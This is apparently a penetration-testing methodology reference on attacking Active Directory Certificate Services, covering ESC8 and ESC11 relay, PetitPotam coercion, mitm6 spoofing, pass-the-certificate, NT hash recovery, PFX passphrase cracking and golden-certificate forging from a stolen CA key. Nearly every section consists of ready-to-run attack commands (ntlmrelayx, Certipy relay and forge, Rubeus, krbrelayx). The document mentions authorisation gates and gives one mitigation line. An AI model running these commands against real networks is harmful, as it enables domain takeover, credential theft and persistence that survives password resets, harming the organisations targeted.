# ADCS — Relay to CA Endpoints, Certificate Use & Golden Certificates

## NTLM/Kerberos Relay to AD CS Endpoints

AD CS's HTTP and RPC enrollment interfaces don't require signing by default, so a coerced/relayed
auth relays straight into a certificate request — for the *relayed account*, so escalation needs
coercing a high-value account (DC, Exchange). Coercion/relay mechanics:
`skill_ref('ad-methodology', 'relay-lateral-movement')`.

### ESC8 — Web Enrollment Relay

Web Enrollment (`/certsrv/certfnsh.asp`) doesn't need to run on the CA
itself — it's commonly delegated to a separate IIS "registration
authority" server, which Certipy won't detect (host-only enumeration), so
probe candidate IIS hosts directly.

Where the CA/Web Enrollment runs on a domain controller itself, relaying
the DC's own authentication back to its own host is refused by Windows'
loopback/self-relay check. Instead coerce a different DC or member server
(`skill_ref('ad-methodology', 'relay-lateral-movement')`), or use the
self-relay routes: Kerberos relay
(`skill_ref('ad-methodology', 'kerberos-relay-pac')`) or the CVE-2025-33073
reflection bypass (`skill_ref('ad-methodology', 'relay-ntlm')`).

An NTLM/Negotiate challenge on `/certsrv/` is no proof that the endpoint exists: a site that asks every
path for Windows authentication answers 401 to a path it does not serve, and Certipy reads that 401 as
enrollment enabled. Request the path with an account you hold before a relay is planned or a finding
drafted. The enrollment page (200) confirms the target; a 404 once authenticated settles that the host
has none, on every web port it listens on:

```bash
curl -sk --ntlm -u "$DOMAIN\\$USER:$PASS" -o /dev/null -w '%{http_code}\n' "https://$CA_HOST/certsrv/"
curl -s  --ntlm -u "$DOMAIN\\$USER:$PASS" -o /dev/null -w '%{http_code}\n' "http://$CA_HOST/certsrv/"
```

```bash
# Impacket ntlmrelayx — pick the template matching the coerced account type. PetitPotam/PrinterBug
# coerce over SMB (445): book 445 where the victim reaches the pod directly, else <SMB_RECEIVER>
# behind a pivot ($ATTACKER_IP = the pivot); WebDAV-coerced auth from a WebClient host (DCs
# normally lack it): <HTTP_RECEIVER>, no pivot (skill_ref('ad-methodology', 'relay-lateral-movement') § Listener Ports)
ntlmrelayx.py -t http://$PKI.$DOMAIN/certsrv/certfnsh.asp --adcs --template DomainController <SMB_RECEIVER>
/opt/tools/PetitPotam/venv/bin/python3 /opt/tools/PetitPotam/PetitPotam.py -d '' -u '' -p '' $ATTACKER_IP $TARGET_IP   # coerce, unauthenticated variant

# Certipy's built-in relay — SMB receiver only; bind the direct or pivot form in § Listener Ports
# of skill_ref('ad-methodology', 'relay-lateral-movement') (book 445 direct, else loopback behind the pivot)
/opt/tools/Certipy/venv/bin/certipy relay -target "http://$CA_HOST" -template DomainController -interface $ATTACKER_IP -port 445

# Kerberos-relay variant (krbrelayx + mitm6, for AD CS hosts that don't accept NTLM): both are
# operator setup (skill_ref('ad-methodology', 'relay-lateral-movement') § Listener Ports), so both lines are handed back
/opt/tools/krbrelayx/venv/bin/python3 /opt/tools/krbrelayx/krbrelayx.py --target http://$CA/certsrv -ip $ATTACKER_IP --victim target.domain.local --adcs --template Machine
mitm6 --domain domain.local --host-allowlist target.domain.local --relay $CA.domain.local -v

# Use the relayed cert
Rubeus.exe asktgt /user:dc1$ /certificate:<base64-cert> /ptt
```

### ESC11 — RPC (ICPR) Relay

Same relay concept against the `MS-ICPR` RPC enrollment interface instead
of HTTP — exploitable when `IF_ENFORCEENCRYPTICERTREQUEST` (RPC packet
privacy) is **not** set, i.e. `Enforce Encryption for Requests: Disabled`
in `certipy find` output.

```bash
/opt/tools/Certipy/venv/bin/certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -stdout | grep -A1 ESC11
/opt/tools/Certipy/venv/bin/certipy relay -target rpc://$DC_HOST -ca 'DOMAIN-CA' -template DomainController -interface $ATTACKER_IP -port 445   # direct form: book 445; pivot form in § Listener Ports of skill_ref('ad-methodology', 'relay-lateral-movement')
# or
ntlmrelayx.py -t rpc://$DC_IP -rpc-mode ICPR -icpr-ca-name lab-DC-CA <SMB_RECEIVER>
/opt/tools/Certipy/venv/bin/certipy auth -pfx dc.pfx -dc-ip $DC_IP
```

Mitigation reference: `certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST` then restart `certsvc`.


## Using an Obtained Certificate, Golden Certs, Errors & Tools

```bash
# Pass-the-Certificate → TGT (Linux)
/opt/tools/Certipy/venv/bin/certipy auth -pfx target.pfx -dc-ip $DC_IP
/opt/tools/PKINITtools/venv/bin/python3 /opt/tools/PKINITtools/gettgtpkinit.py -cert-pfx target.pfx -pfx-pass "$PASS" "$DOMAIN/$USER" out.ccache

# Pass-the-Certificate → TGT (Windows)
Rubeus.exe asktgt /user:$USER /certificate:cert.pfx /password:"$PASS" /domain:$DOMAIN /dc:$DC /show

# UnPAC-the-Hash — recover the account's NT hash from the AS-REP encryption key
/opt/tools/Certipy/venv/bin/certipy auth -pfx user.pfx -dc-ip $DC_IP -username user -domain $DOMAIN
Rubeus.exe asktgt /getcredentials /user:$USER /certificate:$B64_CERT /domain:$DOMAIN /dc:$DC /show
```

If the DC doesn't support PKINIT (`KDC_ERROR_CLIENT_NOT_TRUSTED`), fall
back to Schannel via `certipy auth ... -ldap-shell` (interactive: a session), then pivot through
RBCD from that LDAP session rather than requesting a TGT directly.
`KDC_ERR_PADATA_TYPE_NOSUPP` (expired-looking CA) still allows Pass-the-
Certificate over Schannel — the DC's LDAPS only checks the SAN, not PKINIT
support.

### A certificate file found on a host (`.pfx` / `.p12`)

Read the file before judging it:

```bash
openssl pkcs12 -in found.pfx -info -noout -passin pass:    # empty-passphrase test
```

A MAC verification failure means a passphrase is set, not that the file is corrupt — if it was pulled over a
shell, compare its size and hash with the source first. A set passphrase is recovered offline:
`pfx2john.py found.pfx > found.hash`, then the full-path John binary (bare `john` cannot find its home):
`/opt/tools/john/run/john --format=pfx --wordlist=/usr/share/wordlists/rockyou.txt --max-run-time=<seconds>
--session=<name> --pot=<evidence-potfile> found.hash`. The format's home:
`skill_ref('password-auditing-methodology', 'hash-identification')`. The crack is the operator's `crack` gate:
`gate_request(kind="crack", target=<found.hash as it stands in the command>, tried=<what was read first>,
next_step=<that exact John command, its wordlist and --max-run-time cap>)`, then end the turn — one hash file per
approval (`skill_ref('password-auditing-methodology', 'authorised-offline-audit')`).

Once open, the subject/SAN says whose certificate it is and the EKU what it can do:

```bash
openssl pkcs12 -in found.pfx -nokeys | openssl x509 -noout -subject -issuer -ext extendedKeyUsage,subjectAltName
```

- Client Authentication EKU → PKINIT as that principal:
  `/opt/tools/Certipy/venv/bin/certipy auth -pfx found.pfx -dc-ip $DC_IP` (the UnPAC-the-Hash variant above
  yields the NT hash).
- Code Signing only → it signs, it does not log on.

The passphrase is itself a credential candidate — for the certificate's owner and for reuse: evidence file,
`record_cred`, and any use is `cred-use` (`rules/core.md` §2).


## Golden Certificates & CA Private Key Theft

If the CA server itself is compromised, its private key (`certsrv.msc`
backup, `certutil -backupKey`, `certipy ca -backup`, or Mimikatz `crypto::
certificates /export`) can sign **arbitrary** certificates for any
identity — a "golden certificate".

```bash
/opt/tools/Certipy/venv/bin/certipy ca -u 'administrator@corp.local' -p 'Pass' -dc-ip $DC_IP -target 'CA.CORP.LOCAL' -config 'CA.CORP.LOCAL\CORP-CA' -backup
/opt/tools/Certipy/venv/bin/certipy forge -ca-pfx 'CORP-CA.pfx' -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' -crl 'ldap:///'
/opt/tools/Certipy/venv/bin/certipy auth -pfx administrator_forged.pfx -dc-ip $DC_IP
```

Omitting `-crl` can cause `KDC_ERROR_CLIENT_NOT_TRUSTED` (KDC checks for a
CDP extension's presence, not an active CRL fetch); `-sid` is required
under post-KB5014754 strong-mapping enforcement.


## Common Error Messages

| Error | Meaning |
|---|---|
| `CERTSRV_E_TEMPLATE_DENIED` | No enroll permission on the template |
| `KDC_ERR_INCONSISTENT_KEY_PURPOSE` | Certificate EKU doesn't permit PKINIT client auth |
| `KDC_ERROR_CLIENT_NOT_TRUSTED` | PKINIT unsupported/untrusted — try another DC or fall back to Pass-the-Cert over Schannel |
| `KDC_ERR_PADATA_TYPE_NOSUPP` | CA looks expired to the KDC — Pass-the-Cert over Schannel still works, LDAPS only checks the SAN |
| "Object SID mismatch" | Strong certificate binding enforced — add `-sid <target-SID>` |


## Tools

Certify (Windows, C#), Certipy (cross-platform, Python — the default for
enumeration and most exploitation here), bloodyAD (LDAP-native attribute
writes), modifyCertTemplate (precise per-attribute template edits; not in the image — operator-provisioned),
PowerView (`Set-DomainObject`/`Add-DomainObjectAcl`), Rubeus (TGT
request/UnPAC/PTT), PKINITtools (`gettgtpkinit.py`/`getnthash.py`),
Whisker/`certipy shadow` (Shadow Credentials), PSPKI (CA administration
from Windows), Impacket `ntlmrelayx.py`/`dacledit.py`, PetitPotam/
krbrelayx/mitm6 (coercion + relay), ForgeCert (golden certificate forging
on Windows). Exec paths for the alias-only ones (Certipy, PKINITtools,
PetitPotam, krbrelayx): `skill_ref('ad-methodology', 'tooling')` § Exec-safe tool invocations.

## Next steps

- Coercion/relay setup behind ESC8/ESC11 → `skill_ref('ad-methodology', 'relay-lateral-movement')`
- Victim hashes for ESC9/10/14: Shadow Credentials → `references/adcs-shadow-credentials.md`; RBCD → `skill_ref('ad-methodology', 'kerberos-delegation')`; UnPAC-the-Hash → `skill_ref('ad-methodology', 'kerberos-relay-pac')` § UnPAC-the-Hash
- Golden certificates → § Golden Certificates & CA Private Key Theft above; weakened template ACL → `references/adcs-templates.md` § ESC4 — Template ACL Abuse
- Cross-forest/cross-domain CA trust → `skill_ref('ad-methodology', 'trusts')`
- AD CS presence during recon → `skill_ref('ad-methodology', 'recon')`

## AD CS Persistence (pointer)

Certificate Services' own persistence family — golden certificate from a stolen CA key
(DPERSIST1), rogue CA trusted via `NTAuthCertificates` (DPERSIST2), malicious ACLs on
CA/template objects (DPERSIST3) — survives password resets and, for a stolen CA key, even
krbtgt rotation. Sign-off and removal: `skill_load('ad-methodology')` § Actions Requiring Explicit Client Sign-Off.
